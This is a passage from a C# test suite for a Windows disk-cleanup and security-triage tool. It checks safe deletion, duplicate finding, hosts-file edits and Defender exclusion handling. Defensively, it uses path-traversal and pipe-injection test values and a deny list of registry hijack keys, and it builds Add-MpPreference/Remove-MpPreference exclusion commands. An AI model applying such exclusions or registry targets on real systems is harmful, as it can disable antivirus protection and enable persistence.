            string resolvedAe = CleanupCatalog.ResolveAfterEffectsDiskCacheSubdir(fakeWork, fakeRootDrive);
            if (!string.Equals(resolvedAe, aeChild, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("ResolveAfterEffectsDiskCacheSubdir вернул неверный путь: " + (resolvedAe ?? "null"));
            }

            // Сохранность атрибута ReadOnly у непустой папки при попытке TryRemoveEmptyDirectory
            string roDir = Path.Combine(sandbox, "readonly_nonempty");
            Directory.CreateDirectory(roDir);
            File.WriteAllText(Path.Combine(roDir, "keep.tmp"), "x");
            File.SetAttributes(roDir, File.GetAttributes(roDir) | FileAttributes.ReadOnly);

            int rmErr;
            bool removed = NativeWin32.TryRemoveEmptyDirectory(roDir, out rmErr);
            if (removed)
            {
                throw new Exception("Непустая папка не должна была удалиться!");
            }
            bool stillReadOnly = (File.GetAttributes(roDir) & FileAttributes.ReadOnly) != 0;
            File.SetAttributes(roDir, FileAttributes.Normal);
            if (!stillReadOnly)
            {
                throw new Exception("TryRemoveEmptyDirectory снял атрибут ReadOnly с непустой папки!");
            }
        }

        private static void TestHtmlReport(string sandbox)
        {
            ScanResult scan = new ScanResult();
            scan.DriveRoot = "C:\\";
            scan.DriveBefore = new DriveUsageInfo { DriveRoot = "C:\\", TotalBytes = 1000L * 1024 * 1024 * 1024, FreeBytes = 80L * 1024 * 1024 * 1024 };
            scan.DriveAfter = new DriveUsageInfo { DriveRoot = "C:\\", TotalBytes = 1000L * 1024 * 1024 * 1024, FreeBytes = 230L * 1024 * 1024 * 1024 };
            scan.InstalledPrograms.Add(new InstalledProgramEntry
            {
                DisplayName = "Adobe Photoshop 2024",
                DisplayVersion = "25.0",
                Publisher = "Adobe",
                EstimatedSizeBytes = 6L * 1024 * 1024 * 1024,
                HasMultipleVersions = true
            });

            CleanSummary clean = new CleanSummary();
            clean.DryRun = false;
            clean.DriveBefore = scan.DriveBefore;
            clean.DriveAfter = scan.DriveAfter;
            clean.TotalFreedBytes = 150L * 1024 * 1024 * 1024;
            clean.Items.Add(new CleanItemResult
            {
                ItemId = "green_temp",
                ItemName = "Временные файлы Windows",
                Zone = RiskZone.Green,
                DeletedFiles = 420,
                FreedBytes = 150L * 1024 * 1024 * 1024,
                Message = "Освобождено 150 ГБ"
            });

            SecurityReport sec = new SecurityReport();
            sec.DefenderEnabled = true;
            sec.RealTimeProtectionEnabled = true;
            sec.DefenderStatusText = "Антивирус: Вкл, защита: Вкл";
            sec.Verdict = "Обнаружены риски (требуется ручная проверка)";
            // Добавляем 30 OK-записей ПЕРЕД критическим ALERT — сортировка обязана вынести ALERT в топ-25!
            for (int i = 0; i < 30; i++)
            {
                sec.Findings.Add(new SecurityFinding { Severity = "OK", Category = "Тест", Title = "OK_" + i });
            }
            sec.Findings.Add(new SecurityFinding { Severity = "ALERT", Category = "Исключения Defender", Title = "CRITICAL_EXCLUSION_ALERT" });

            string htmlPath = Path.Combine(sandbox, "test_report.html");
            HtmlReportGenerator.SaveReport(htmlPath, scan, clean, sec);

            if (!File.Exists(htmlPath))
            {
                throw new Exception("HTML-файл отчёта не создан.");
            }
            string content = File.ReadAllText(htmlPath, Encoding.UTF8);
            string[] mustContain = new string[]
            {
                "charset=\"UTF-8\"",
                "<svg",
                "БЫЛО",
                "СТАЛО",
                "личные файлы",
                "Временные файлы Windows",
                "Adobe Photoshop 2024",
                "несколько версий",
                "CRITICAL_EXCLUSION_ALERT"
            };
            for (int i = 0; i < mustContain.Length; i++)
            {
                if (content.IndexOf(mustContain[i], StringComparison.OrdinalIgnoreCase) < 0)
                {
                    throw new Exception("В HTML-отчёте отсутствует обязательный фрагмент: " + mustContain[i]);
                }
            }
        }

        private static void TestWinapp2Parser(string sandbox)
        {
            string appCache = Path.Combine(sandbox, "winapp2_app\\cache");
            string subKeepDir = Path.Combine(appCache, "keep_dir");
            string wildProfileDir = Path.Combine(appCache, "profiles\\p1");
            string wildKeepSub = Path.Combine(wildProfileDir, "keep");
            Directory.CreateDirectory(appCache);
            Directory.CreateDirectory(subKeepDir);
            Directory.CreateDirectory(wildKeepSub);

            string junkLog = Path.Combine(appCache, "old.log");
            string keepDb = Path.Combine(appCache, "important.db");
            string keepSubFile = Path.Combine(subKeepDir, "nested.log");
            string wildJunk = Path.Combine(wildProfileDir, "temp.log");
            string wildKeepDb = Path.Combine(wildProfileDir, "profile_keep.db");
            string wildKeepNested = Path.Combine(wildKeepSub, "inside_keep.log");
            File.WriteAllBytes(junkLog, new byte[2048]);
            File.WriteAllBytes(keepDb, new byte[4096]);
            File.WriteAllBytes(keepSubFile, new byte[1024]);
            File.WriteAllBytes(wildJunk, new byte[1536]);
            File.WriteAllBytes(wildKeepDb, new byte[3072]);
            File.WriteAllBytes(wildKeepNested, new byte[1024]);

            string userProf = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string desktopDir = Path.Combine(userProf, "Desktop");
            string downloadsDir = Path.Combine(userProf, "Downloads");
            string localTempDir = Path.Combine(userProf, "AppData\\Local\\Temp");
            string localMsDir = Path.Combine(userProf, "AppData\\Local\\Microsoft");
            string driveRoot = FormatHelper.NormalizeDriveRoot(sandbox);

            string ini =
                "; test winapp2\r\n" +
                "[RegOnly Rule *]\r\n" +
                "Section=Test\r\n" +
                "DetectFile=" + appCache + "\r\n" +
                "Default=True\r\n" +
                "RegKey1=HKCU\\Software\\FakeApp\\MRU\r\n" +
                "\r\n" +
                "[RedZone Rule *]\r\n" +
                "Section=Test\r\n" +
                "DetectFile=" + appCache + "\r\n" +
                "Default=True\r\n" +
                "FileKey1=" + desktopDir + "|*.*|RECURSE\r\n" +
                "\r\n" +
                "[BroadContainers REMOVESELF *]\r\n" +
                "Section=Test\r\n" +
                "DetectFile=" + appCache + "\r\n" +
                "FileKey1=%WinDir%\\Temp|*.*|REMOVESELF\r\n" +
                "FileKey2=" + localTempDir + "|*.*|REMOVESELF\r\n" +
                "FileKey3=" + localMsDir + "|*.*|REMOVESELF\r\n" +
                "FileKey4=" + downloadsDir + "|*.*|REMOVESELF\r\n" +
                "FileKey5=C:drive_relative_bad|*.*|RECURSE\r\n" +
                "\r\n" +
                "[Undetected App *]\r\n" +
                "Section=Test\r\n" +
                "DetectFile=" + Path.Combine(sandbox, "does_not_exist_xyz") + "\r\n" +
                "FileKey1=" + appCache + "|*.log\r\n" +
                "\r\n" +
                "[Good App Cache *]\r\n" +
                "LangSecRef=3024\r\n" +
                "DetectOS=6.1|\r\n" +
                "DetectFile=" + appCache + "\r\n" +
                "Default=True\r\n" +
                "RegKey1=HKCU\\Software\\ShouldBeIgnored\r\n" +
                "FileKey1=" + appCache + "|*.*|RECURSE\r\n" +
                "ExcludeKey1=FILE|" + appCache + "|important.db\r\n" +
                "ExcludeKey2=PATH|" + subKeepDir + "|*\r\n" +
                "ExcludeKey3=FILE|" + Path.Combine(appCache, "profiles\\*") + "|profile_keep.db\r\n" +
                "ExcludeKey4=PATH|" + Path.Combine(appCache, "profiles\\*\\keep") + "|*.*\r\n";

            List<string> profiles = new List<string> { userProf };
            List<CleanupItem> parsed = Winapp2Parser.ParseFromText(ini, driveRoot, profiles, true);

            if (parsed.Count != 1)
            {
                throw new Exception("Ожидалось ровно 1 валидное правило Winapp2 (RegOnly, RedZone, BroadContainers и Undetected должны отброситься), получено: " + parsed.Count);
            }

            CleanupItem rule = parsed[0];
            if (rule.Source != CleanupSource.Winapp2 || rule.DefaultChecked || rule.IsChecked || rule.Zone != RiskZone.Yellow)
            {
                throw new Exception("Правило Winapp2 нарушило политику безопасности (должно быть Source=Winapp2, Zone=Yellow, DefaultChecked=false)!");
            }
            if (!string.Equals(rule.Name, "Good App Cache", StringComparison.Ordinal))
            {
                throw new Exception("Неверное имя правила Winapp2: " + rule.Name);
            }

            // Проверяем FastScanner + ExcludeKey (включая wildcards * в пути): должен видеть ТОЛЬКО old.log (2048) и temp.log (1536) = 3584 Б
            FastScanner.EstimateSingleItem(rule, null, null, CancellationToken.None);
            if (rule.EstimatedFiles != 2 || rule.EstimatedBytes != (2048 + 1536))
            {
                throw new Exception(string.Format("FastScanner не учёл ExcludeKey/wildcard: ожидалось 2 файла (3584 Б), получено {0} ({1} Б)",
                    rule.EstimatedFiles, rule.EstimatedBytes));
            }

            // Проверяем SafeDeleter + ExcludeKey: old.log и temp.log удаляются, все исключённые файлы ОБЯЗАНЫ выжить!
            CleanSummary summary = SafeDeleter.Execute(driveRoot, new List<CleanupItem> { rule }, false, CancellationToken.None, null, null, Path.Combine(sandbox, "t9_journal.csv"));
            if (File.Exists(junkLog) || File.Exists(wildJunk))
            {
                throw new Exception("Файлы old.log/temp.log по правилу Winapp2 не были удалены.");
            }
            if (!File.Exists(keepDb) || !File.Exists(keepSubFile) || !File.Exists(wildKeepDb) || !File.Exists(wildKeepNested))
            {
                throw new Exception("КРИТИЧНО: ExcludeKey (буквальный или с wildcard в пути) не защитил файл!");
            }
            if (summary.TotalDeletedFiles != 2 || summary.TotalFreedBytes != (2048 + 1536))
            {
                throw new Exception("Неверные счётчики SafeDeleter для Winapp2: " + summary.TotalDeletedFiles + " / " + summary.TotalFreedBytes);
            }

            // Проверяем валидацию UpdateFromGitHub (HTTPS, нет '..', расширение .ini)
            string dlMsg;
            if (Winapp2Parser.UpdateFromGitHub("http://example.com/Winapp2.ini", Path.Combine(sandbox, "ok.ini"), out dlMsg, CancellationToken.None))
            {
                throw new Exception("UpdateFromGitHub разрешил небезопасный HTTP URL!");
            }
            if (Winapp2Parser.UpdateFromGitHub("https://example.com/Winapp2.ini", Path.Combine(sandbox, "..\\evil.ini"), out dlMsg, CancellationToken.None))
            {
                throw new Exception("UpdateFromGitHub разрешил path traversal '..'!");
            }
            if (Winapp2Parser.UpdateFromGitHub("https://example.com/Winapp2.ini", Path.Combine(sandbox, "evil.exe"), out dlMsg, CancellationToken.None))
            {
                throw new Exception("UpdateFromGitHub разрешил сохранение не в .ini!");
            }
        }

        private static void TestDuplicateFinder(string sandbox)
        {
            // Создаём временную песочницу вне AppData\Local (т.к. DuplicateFinder намеренно защищает AppData и ProgramData!)
            string dupDir = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonDocuments),
                "DiskTriage_DupTest_" + System.Diagnostics.Process.GetCurrentProcess().Id);
            try
            {
                Directory.CreateDirectory(dupDir);
            }
            catch
            {
                dupDir = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "_DiskTriage_DupTest_" + System.Diagnostics.Process.GetCurrentProcess().Id);
                Directory.CreateDirectory(dupDir);
            }

            try
            {
                string subDir = Path.Combine(dupDir, "copy_folder");
                Directory.CreateDirectory(subDir);

                // Генерируем 200 КБ (> 128 КБ, чтобы проверить и частичный 64+64 КБ SHA-256, и полный SHA-256)
                byte[] payloadA = new byte[200 * 1024];
                byte[] payloadB = new byte[200 * 1024];
                for (int i = 0; i < payloadA.Length; i++)
                {
                    payloadA[i] = (byte)((i * 31 + 7) & 0xFF);
                    payloadB[i] = payloadA[i];
                }
                // Отличается в середине файла (после 64 КБ и до последних 64 КБ!) — проверка Этапа 3 (полный SHA-256)!
                payloadB[100 * 1024] ^= 0x55;

                string origFile = Path.Combine(dupDir, "video_orig.bin");
                string copyFile = Path.Combine(subDir, "video_copy.bin");
                string midDiffFile = Path.Combine(dupDir, "video_mid_diff.bin");

                File.WriteAllBytes(origFile, payloadA);
                File.WriteAllBytes(copyFile, payloadA);
                File.WriteAllBytes(midDiffFile, payloadB);

                // Создаём NTFS hardlink на origFile — он НЕ должен считаться дубликатом!
                string hardlinkFile = Path.Combine(subDir, "video_hardlink.bin");
                string mkOut;
                int hlCode = SystemInspectors.RunProcessCapture("cmd.exe", string.Format("/c mklink /H \"{0}\" \"{1}\"", hardlinkFile, origFile), 10000, out mkOut);

                File.SetLastWriteTimeUtc(origFile, DateTime.UtcNow.AddDays(-5));
                File.SetLastWriteTimeUtc(copyFile, DateTime.UtcNow.AddDays(-1));

                DuplicateScanResult res = DuplicateFinder.FindDuplicates(dupDir, 64 * 1024, DuplicateScanScope.CustomFolder, CancellationToken.None, null);
                if (res.Groups.Count != 1)
                {
                    throw new Exception("Ожидалась ровно 1 группа точных дубликатов (midDiffFile не должен попасть!), получено: " + res.Groups.Count);
                }
                if (res.Groups[0].Files.Count != 2 || res.TotalWastedBytes != 200 * 1024)
                {
                    throw new Exception("Неверный состав группы дубликатов (hardlink должен игнорироваться!): " + res.Groups[0].Files.Count + " / " + res.TotalWastedBytes);
                }
                if (hlCode == 0 && res.SkippedHardlinks < 1)
                {
                    throw new Exception("DuplicateFinder не зафиксировал пропуск NTFS hardlink!");
                }
                if (!res.Groups[0].Files[0].IsRecommendedOriginal || !string.Equals(res.Groups[0].Files[0].Path, origFile, StringComparison.OrdinalIgnoreCase))
                {
                    throw new Exception("Самый старый файл должен быть отмечен как IsRecommendedOriginal!");
                }

                // ЖЁСТКИЙ ИНВАРИАНТ #1: попытка удалить ВСЕ копии в группе обязана быть заблокирована!
                DuplicateRecycleResult blocked = DuplicateFinder.MoveDuplicatesToRecycleBin(
                    res,
                    new List<string> { origFile, copyFile },
                    CancellationToken.None,
                    null);

                if (blocked.Success || blocked.MovedCount != 0)
                {
                    throw new Exception("КРИТИЧНО: DuplicateFinder разрешил удалить ВСЕ копии в группе!");
                }
                if (!File.Exists(origFile) || !File.Exists(copyFile))
                {
                    throw new Exception("При заблокированной операции файлы не должны были исчезнуть!");
                }

                // ЖЁСТКИЙ ИНВАРИАНТ #2: если оригинал уже исчез с диска, повторный вызов на том же scanResult НЕ должен удалять последнюю копию!
                File.Delete(origFile);
                DuplicateRecycleResult blockedStale = DuplicateFinder.MoveDuplicatesToRecycleBin(
                    res,
                    new List<string> { copyFile },
                    CancellationToken.None,
                    null);
                if (blockedStale.Success || blockedStale.MovedCount != 0 || !File.Exists(copyFile))
                {
                    throw new Exception("КРИТИЧНО: DuplicateFinder удалил последнюю оставшуюся копию при устаревшем scanResult!");
                }

                // Защита облачных папок, AppData, ProgramData и баз/ключей в DuplicateFinder
                string[] mustProtectDup = new string[]
                {
                    @"C:\Users\User\OneDrive\video.mp4",
                    @"C:\Users\User\OneDrive - Company\archive.zip",
                    @"C:\Users\User\Dropbox\clip.mov",
                    @"C:\Users\User\Яндекс.Диск\photo.jpg",
                    @"D:\Google Drive\file.bin",
                    @"C:\Users\User\AppData\Local\Discord\app.asar",
                    @"C:\Users\User\AppData\Roaming\App\lib.dll",
                    @"C:\ProgramData\SomeApp\data.bin",
                    @"D:\Work\1cbase.1cd",
                    @"D:\Work\catalog.lrcat",
                    @"D:\Work\vpn.ovpn",
                    Path.Combine(sandbox, "inside_appdata_temp.bin")
                };
                for (int i = 0; i < mustProtectDup.Length; i++)
                {
                    if (!DuplicateFinder.IsSystemProtectedPath(mustProtectDup[i]))
                    {
                        throw new Exception("DuplicateFinder НЕ защитил путь: " + mustProtectDup[i]);
                    }
                }
                if (DuplicateFinder.IsSystemProtectedPath(@"C:\Users\User\Downloads\movie_copy.mkv"))
                {
                    throw new Exception("DuplicateFinder ошибочно заблокировал обычную папку Downloads!");
                }
            }
            finally
            {
                try
                {
                    if (Directory.Exists(dupDir)) Directory.Delete(dupDir, true);
                }
                catch
                {
                }
            }
        }

        private static void TestProgramUninstaller()
        {
            string exe;
            string args;

            // 1. MsiExec /I -> /X
            if (!ProgramUninstaller.ParseUninstallCommand("MsiExec.exe /I{12345678-1234-1234-1234-1234567890AB}", out exe, out args))
            {
                throw new Exception("Не удалось разобрать команду MsiExec.");
            }
            if (!string.Equals(exe, "MsiExec.exe", StringComparison.OrdinalIgnoreCase) ||
                !string.Equals(args, "/X{12345678-1234-1234-1234-1234567890AB}", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("MsiExec /I не заменился на /X: exe=" + exe + ", args=" + args);
            }

            // 2. Путь в кавычках с пробелами
            if (!ProgramUninstaller.ParseUninstallCommand("\"C:\\Program Files\\My App\\unins000.exe\" /VERYSILENT", out exe, out args))
            {
                throw new Exception("Не удалось разобрать путь в кавычках.");
            }
            if (exe != @"C:\Program Files\My App\unins000.exe" || args != "/VERYSILENT")
            {
                throw new Exception("Неверный разбор пути в кавычках: exe=" + exe + ", args=" + args);
            }

            // 3. Путь БЕЗ кавычек с пробелами + аргументы
            if (!ProgramUninstaller.ParseUninstallCommand("C:\\Program Files (x86)\\Old Soft\\uninstall.exe /S --keep", out exe, out args))
            {
                throw new Exception("Не удалось разобрать путь без кавычек с пробелами.");
            }
            if (exe != @"C:\Program Files (x86)\Old Soft\uninstall.exe" || args != "/S --keep")
            {
                throw new Exception("Неверный разбор пути без кавычек: exe=" + exe + ", args=" + args);
            }

            // 4. MsiExec -i "{GUID}" + мусорные символы без краша + блокировка quiet-only без allowQuiet
            if (!ProgramUninstaller.ParseUninstallCommand("msiexec -i \"{ABCD-1234}\"", out exe, out args) ||
                !string.Equals(args, "/X \"{ABCD-1234}\"", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("MsiExec -i с кавычками не преобразовался в /X: " + args);
            }
            ProgramUninstaller.ParseUninstallCommand("bad<path>|x.exe /u", out exe, out args);

            InstalledProgramEntry quietOnly = new InstalledProgramEntry();
            quietOnly.DisplayName = "SilentApp";
            quietOnly.UninstallString = "";
            quietOnly.QuietUninstallString = "\"C:\\App\\uninst.exe\" /S";
            if (!ProgramUninstaller.IsQuietOnly(quietOnly))
            {
                throw new Exception("IsQuietOnly должен возвращать true для quiet-only программы.");
            }
            string qErr;
            if (ProgramUninstaller.LaunchUninstaller(quietOnly, out qErr))
            {
                throw new Exception("LaunchUninstaller без allowQuiet не должен молча запускать QuietUninstallString!");
            }
        }

        private static void TestSecurityRemediation(string sandbox)
        {
            // 1. Изолированный тест CommentHostsLineInFile в песочнице (боевой hosts не затрагивается!)
            string fakeHosts = Path.Combine(sandbox, "hosts_test");
            string origContent =
                "# Test hosts header\r\n" +
                "127.0.0.1 localhost\r\n" +
                "0.0.0.0 update.microsoft.com\r\n" +
                "127.0.0.1 dev.local\r\n";
            File.WriteAllText(fakeHosts, origContent, new UTF8Encoding(false));

            string msg;
            if (!SecurityTriage.CommentHostsLineInFile(fakeHosts, "0.0.0.0 update.microsoft.com", out msg))
            {
                throw new Exception("CommentHostsLineInFile не закомментировал целевую строку: " + msg);
            }

            string bakPath = fakeHosts + ".disktriage.bak";
            if (!File.Exists(bakPath))
            {
                throw new Exception("Не создан резервный файл hosts.disktriage.bak!");
            }
            string bakText = File.ReadAllText(bakPath, Encoding.UTF8);
            if (bakText.IndexOf("0.0.0.0 update.microsoft.com", StringComparison.Ordinal) < 0 ||
                bakText.IndexOf("# [DiskTriage disabled]", StringComparison.Ordinal) >= 0)
            {
                throw new Exception("Бэкап hosts.disktriage.bak не содержит исходное содержимое!");
            }

            string updatedText = File.ReadAllText(fakeHosts, Encoding.UTF8);
            if (updatedText.IndexOf("# [DiskTriage disabled] 0.0.0.0 update.microsoft.com", StringComparison.Ordinal) < 0)
            {
                throw new Exception("Целевая строка hosts не получила префикс # [DiskTriage disabled]!");
            }
            if (updatedText.IndexOf("\n127.0.0.1 localhost", StringComparison.Ordinal) < 0 ||
                updatedText.IndexOf("\n127.0.0.1 dev.local", StringComparison.Ordinal) < 0)
            {
                throw new Exception("Соседние строки hosts были повреждены!");
            }
            if (updatedText.IndexOf("# [DiskTriage disabled] 127.0.0.1 dev.local", StringComparison.Ordinal) >= 0)
            {
                throw new Exception("Лишняя строка dev.local была ошибочно закомментирована!");
            }

            // Повторный вызов для уже закомментированной строки должен вернуть false
            if (SecurityTriage.CommentHostsLineInFile(fakeHosts, "0.0.0.0 update.microsoft.com", out msg))
            {
                throw new Exception("Повторное комментирование уже закомментированной строки должно возвращать false!");
            }

            // 2. Проверка BuildDefenderRemovalCommand (строго через $env:DT_EXCL_VALUE, без подстановки сырой строки)
            string cmdPath = SecurityTriage.BuildDefenderRemovalCommand(SecurityRemediationKind.RemoveDefenderExclusionPath);
            string cmdProc = SecurityTriage.BuildDefenderRemovalCommand(SecurityRemediationKind.RemoveDefenderExclusionProcess);
            string cmdExt = SecurityTriage.BuildDefenderRemovalCommand(SecurityRemediationKind.RemoveDefenderExclusionExtension);
            string cmdNone = SecurityTriage.BuildDefenderRemovalCommand(SecurityRemediationKind.None);

            if (cmdPath.IndexOf("Remove-MpPreference -ExclusionPath $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0 ||
                cmdProc.IndexOf("Remove-MpPreference -ExclusionProcess $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0 ||
                cmdExt.IndexOf("Remove-MpPreference -ExclusionExtension $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0)
            {
                throw new Exception("BuildDefenderRemovalCommand не использует безопасную переменную $env:DT_EXCL_VALUE!");
            }
            if (!string.IsNullOrEmpty(cmdNone))
            {
                throw new Exception("BuildDefenderRemovalCommand(None) должен возвращать пустую строку!");
            }

            // 3. Проверка строгого белого списка веток реестра Run/RunOnce
            RegistryHive hive;
            string subKey;
            string[] allowedRunKeys = new string[]
            {
                @"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                @"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
                @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
                @"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"
            };
            for (int i = 0; i < allowedRunKeys.Length; i++)
            {
                if (!SecurityTriage.IsAllowedStartupRunKey(allowedRunKeys[i], out hive, out subKey))
                {
                    throw new Exception("Белый список Run/RunOnce отклонил валидную ветку: " + allowedRunKeys[i]);
                }
            }

            string[] forbiddenRunKeys = new string[]
            {
                "",
                @"HKLM\SYSTEM\CurrentControlSet\Services",
                @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
                @"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SubKey",
                @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\..\Policies",
                @"HKCR\exefile\shell\open\command"
            };
            for (int i = 0; i < forbiddenRunKeys.Length; i++)
            {
                if (SecurityTriage.IsAllowedStartupRunKey(forbiddenRunKeys[i], out hive, out subKey))
                {
                    throw new Exception("КРИТИЧНО: белый список Run/RunOnce пропустил постороннюю ветку: " + forbiddenRunKeys[i]);
                }
            }

            // 4. Негативная проверка ApplyRemediations: блокировка постороннего реестра и системного PID
            SecurityFinding badReg = new SecurityFinding();
            badReg.Title = "EvilReg";
            badReg.RemediationKind = SecurityRemediationKind.RemoveStartupRunValue;
            badReg.RemediationTarget = @"HKLM\SYSTEM\CurrentControlSet\Services";
            badReg.RemediationSubTarget = "FakeVal";

            SecurityFinding badPid = new SecurityFinding();
            badPid.Title = "SystemPid";
            badPid.RemediationKind = SecurityRemediationKind.TerminateProcess;
            badPid.RemediationTarget = "4";
            badPid.RemediationSubTarget = "System";

            SecurityRemediationSummary badSum = SecurityTriage.ApplyRemediations(
                new List<SecurityFinding> { badReg, badPid },
                CancellationToken.None);
            if (badSum.TotalAttempted != 2 || badSum.Succeeded != 0 || badSum.Failed != 2)
            {
                throw new Exception("ApplyRemediations не заблокировал опасные цели (посторонний реестр / PID 4)!");
            }
        }

        private static void TestTrustStoreAndDefenderBackup(string sandbox)
        {
            string trustFile = Path.Combine(sandbox, "trusted.ini");

            SecurityFinding exclPath = new SecurityFinding();
            exclPath.Severity = "ALERT";
            exclPath.Category = "Исключения Defender";
            exclPath.Title = "Найдено исключение антивируса: [Paths] C:\\Dev\\Мои проекты";
            exclPath.RemediationKind = SecurityRemediationKind.RemoveDefenderExclusionPath;
            exclPath.RemediationTarget = @"C:\Dev\Мои проекты";

            SecurityFinding exclProc = new SecurityFinding();
            exclProc.Severity = "WARN";
            exclProc.Category = "Исключения Defender";
            exclProc.Title = "Найдено исключение антивируса: [Processes] my tool.exe";
            exclProc.RemediationKind = SecurityRemediationKind.RemoveDefenderExclusionProcess;
            exclProc.RemediationTarget = "my tool.exe";

            SecurityFinding runItem = new SecurityFinding();
            runItem.Severity = "ALERT";
            runItem.Category = "Автозагрузка";
            runItem.Title = "[HKCU\\Run] CustomHelper";
            runItem.RemediationKind = SecurityRemediationKind.RemoveStartupRunValue;
            runItem.RemediationTarget = @"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run";
            runItem.RemediationSubTarget = "CustomHelper";

            SecurityFinding hostsItem = new SecurityFinding();
            hostsItem.Severity = "WARN";
            hostsItem.Category = "Файл hosts";
            hostsItem.Title = "Запись в hosts: 127.0.0.1 dev.local";
            hostsItem.RemediationKind = SecurityRemediationKind.CommentHostsEntry;
            hostsItem.RemediationTarget = "127.0.0.1 dev.local";

            SecurityFinding taskItem = new SecurityFinding();
            taskItem.Severity = "WARN";
            taskItem.Category = "Планировщик задач";
            taskItem.Title = "Подозрительная задача: \\MyTask";
            taskItem.RemediationKind = SecurityRemediationKind.DisableScheduledTask;
            taskItem.RemediationTarget = @"\MyTask";

            // 1. Запись и чтение TrustStore в песочнице
            if (!TrustStore.AddTrusted(exclPath, trustFile) ||
                !TrustStore.AddTrusted(runItem, trustFile) ||
                !TrustStore.AddTrusted(hostsItem, trustFile))
            {
                throw new Exception("TrustStore.AddTrusted вернул false для валидной находки!");
            }
            if (!File.Exists(trustFile))
            {
                throw new Exception("Файл trusted.ini не был создан!");
            }

            HashSet<string> loaded = TrustStore.Load(trustFile);
            if (loaded.Count != 3)
            {
                throw new Exception("Неверное число записей в trusted.ini: ожидалось 3, получено " + loaded.Count);
            }
            if (!TrustStore.IsTrusted(exclPath, trustFile) || !TrustStore.IsTrusted(runItem, trustFile) || !TrustStore.IsTrusted(hostsItem, trustFile))
            {
                throw new Exception("TrustStore.IsTrusted не распознал сохранённые находки!");
            }
            if (TrustStore.IsTrusted(exclProc, trustFile) || TrustStore.IsTrusted(taskItem, trustFile))
            {
                throw new Exception("TrustStore.IsTrusted ошибочно пометил недоверенную находку!");
            }

            // 2. Проверка ApplyToReport + CanRemediate == false + ComputeVerdict
            SecurityReport rep = new SecurityReport();
            rep.Findings.Add(exclPath);
            rep.Findings.Add(runItem);
            rep.Findings.Add(hostsItem);
            TrustStore.ApplyToReport(rep, trustFile);
            SecurityTriage.ComputeVerdict(rep);

            if (!exclPath.IsTrusted || exclPath.Severity != "OK" || exclPath.CanRemediate)
            {
                throw new Exception("Доверенная находка должна иметь IsTrusted=true, Severity=OK и CanRemediate=false!");
            }
            if (!runItem.IsTrusted || runItem.Severity != "OK" || runItem.CanRemediate)
            {
                throw new Exception("Доверенная запись Run должна иметь IsTrusted=true, Severity=OK и CanRemediate=false!");
            }
            if (!string.Equals(rep.Verdict, "Чисто", StringComparison.Ordinal))
            {
                throw new Exception("Доверенные находки не должны влиять на вердикт ALERT/WARN, получено: " + rep.Verdict);
            }

            // Убираем из доверенных и проверяем восстановление исходного Severity и CanRemediate
            if (!TrustStore.RemoveTrusted(exclPath, trustFile))
            {
                throw new Exception("TrustStore.RemoveTrusted не удалил запись!");
            }
            TrustStore.ApplyToReport(rep, trustFile);
            SecurityTriage.ComputeVerdict(rep);
            if (exclPath.IsTrusted || exclPath.Severity != "ALERT" || !exclPath.CanRemediate)
            {
                throw new Exception("После RemoveTrusted исходные Severity=ALERT и CanRemediate=true не восстановились!");
            }
            if (rep.Verdict.IndexOf("риск", StringComparison.OrdinalIgnoreCase) < 0)
            {
                throw new Exception("После снятия доверия вердикт должен снова отражать ALERT, получено: " + rep.Verdict);
            }

            // 3. Сохранение и обратный парсинг снимка defender-exclusions-*.txt (с пробелами и кириллицей)
            string backupFile = Path.Combine(sandbox, "backups\\defender-exclusions-20261225-120000.txt");
            List<DefenderExclusionBackupEntry> origEntries = new List<DefenderExclusionBackupEntry>();
            origEntries.Add(new DefenderExclusionBackupEntry(SecurityRemediationKind.RemoveDefenderExclusionPath, @"C:\Users\Тест Пользователь\Мои проекты\App Data"));
            origEntries.Add(new DefenderExclusionBackupEntry(SecurityRemediationKind.RemoveDefenderExclusionProcess, "my custom tool.exe"));
            origEntries.Add(new DefenderExclusionBackupEntry(SecurityRemediationKind.RemoveDefenderExclusionExtension, ".tmp"));

            SecurityTriage.SaveDefenderExclusionsBackup(backupFile, origEntries);
            if (!File.Exists(backupFile))
            {
                throw new Exception("Файл снимка исключений Defender не был создан!");
            }

            List<DefenderExclusionBackupEntry> parsedEntries = SecurityTriage.ParseDefenderExclusionsBackup(backupFile);
            if (parsedEntries.Count != 3)
            {
                throw new Exception("Неверное число записей после парсинга снимка Defender: " + parsedEntries.Count);
            }
            for (int i = 0; i < origEntries.Count; i++)
            {
                if (parsedEntries[i].Kind != origEntries[i].Kind ||
                    !string.Equals(parsedEntries[i].Value, origEntries[i].Value, StringComparison.Ordinal))
                {
                    throw new Exception(string.Format("Расхождение в записи #{0}: ожидалось [{1}] '{2}', получено [{3}] '{4}'",
                        i, origEntries[i].Kind, origEntries[i].Value, parsedEntries[i].Kind, parsedEntries[i].Value));
                }
            }

            // 4. Проверка BuildDefenderAddCommand (строго через $env:DT_EXCL_VALUE, без сырой строки)
            string addPath = SecurityTriage.BuildDefenderAddCommand(SecurityRemediationKind.RemoveDefenderExclusionPath);
            string addProc = SecurityTriage.BuildDefenderAddCommand(SecurityRemediationKind.RemoveDefenderExclusionProcess);
            string addExt = SecurityTriage.BuildDefenderAddCommand(SecurityRemediationKind.RemoveDefenderExclusionExtension);
            string addNone = SecurityTriage.BuildDefenderAddCommand(SecurityRemediationKind.None);

            if (addPath.IndexOf("Add-MpPreference -ExclusionPath $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0 ||
